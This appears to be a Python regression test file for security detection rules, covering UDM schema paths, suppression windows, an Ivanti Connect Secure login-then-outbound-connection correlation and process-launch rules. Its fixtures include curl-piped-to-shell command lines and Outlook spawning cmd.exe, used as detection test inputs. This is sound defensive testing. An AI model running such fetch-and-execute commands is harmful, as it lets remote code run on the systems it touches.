"""Offline regression checks for audited source fields, windows and event roles."""
import json
import re

from common import ROOT, catalog, load, matches, source
from events import ID, TIME, columns, correlate, normalize, unpack


def seconds(token):
    return int(token[:-1]) * {'s': 1, 'm': 60, 'h': 3600, 'd': 86400}[token[-1]]


def check_sources(rows):
    schema = json.loads((ROOT / 'translations/udm_subset.json').read_text())
    for family, row in rows.items():
        text = (ROOT / row['YARA-L']).read_text(encoding='utf8')
        code = '\n'.join(line for line in text.splitlines() if not line.lstrip().startswith('//'))
        paths = set(re.findall(r'\$\w+\.([\w.]+)', code))
        unknown = paths - schema['paths'].keys()
        assert not unknown, (family, 'review new UDM paths', unknown)
        for field, literal in re.findall(r'\$\w+\.([\w.]+)\s*!?=\s*"([^"]+)"', code):
            if field in schema['literals']:
                assert literal in schema['literals'][field], (family, field, literal)
        suppression = re.search(r'suppression_window\s*=\s*(\d+[smhd])', code)
        if suppression:
            window = re.search(r'\bover\s+(\d+[smhd])', code)
            assert window and seconds(suppression[1]) > seconds(window[1]), family


def check_roles(rows):
    family = 'ivanti_connect_secure_chain'
    docs = load(rows[family])
    keys = set(columns(docs))
    login = {ID: 'a', TIME: 1, 'metadata.vendor_name': 'Ivanti', 'metadata.event_type': 'USER_LOGIN',
             'principal.ip': '192.0.2.1', 'target.ip': '192.0.2.2'}
    flow = {ID: 'b', TIME: 2, 'network.direction': 'OUTBOUND', 'metadata.event_type': 'NETWORK_CONNECTION',
            'principal.ip': '192.0.2.2', 'target.ip': '198.51.100.1', 'target.port': 8443}

    def alerts(first, second):
        events = [unpack(normalize(source(docs[0]), event, keys)) for event in (first, second)]
        return list(correlate(family, docs, events))

    assert alerts(login, flow)
    assert not alerts(login, {**flow, 'principal.ip': login['principal.ip']})
    assert not alerts(login, {**flow, 'target.port': 53})
    assert not alerts(login, {**flow, 'target.ip': ''})
    assert alerts({**login, 'metadata.event_type': 'STATUS_UPDATE', 'principal.ip': flow['principal.ip'],
                   'target.ip': '192.0.2.3'}, flow)
    for kind, expected in [('NETWORK_CONNECTION', 'device'), ('USER_CREATION', 'account-host')]:
        event = {ID: 'x', TIME: 1, 'metadata.event_type': kind, 'principal.hostname': 'device',
                 'target.hostname': 'account-host'}
        assert unpack(normalize('udm.normalized', event, {'device_join.hostname'}))[1]['device_join.hostname'] == expected


def check_processes(rows):
    launch = {'metadata.event_type': 'PROCESS_LAUNCH', 'principal.hostname': 'workstation',
              'principal.process.file.full_path': r'C:\Apps\OUTLOOK.EXE',
              'target.process.file.full_path': r'C:\Windows\cmd.exe'}
    doc = load(rows['email_outlook_spawning_script_interpreter'])[0]
    assert matches(doc, launch)
    assert not matches(doc, {**launch, 'target.process.file.full_path': 'notcmd.exe'})
    doc = load(rows['linux_curl_wget_pipe_to_shell'])[0]
    for tail, expected in [('| /usr/bin/bash', True), ('| dash', True), ('| sha256sum', False)]:
        assert matches(doc, {**launch, 'target.process.command_line': 'curl https://example.invalid ' + tail}) == expected


if __name__ == '__main__':
    rows = catalog()
    check_sources(rows)
    check_roles(rows)
    check_processes(rows)
    print(len(rows), 'source schemas and windows checked. Device and process fixtures passed.')
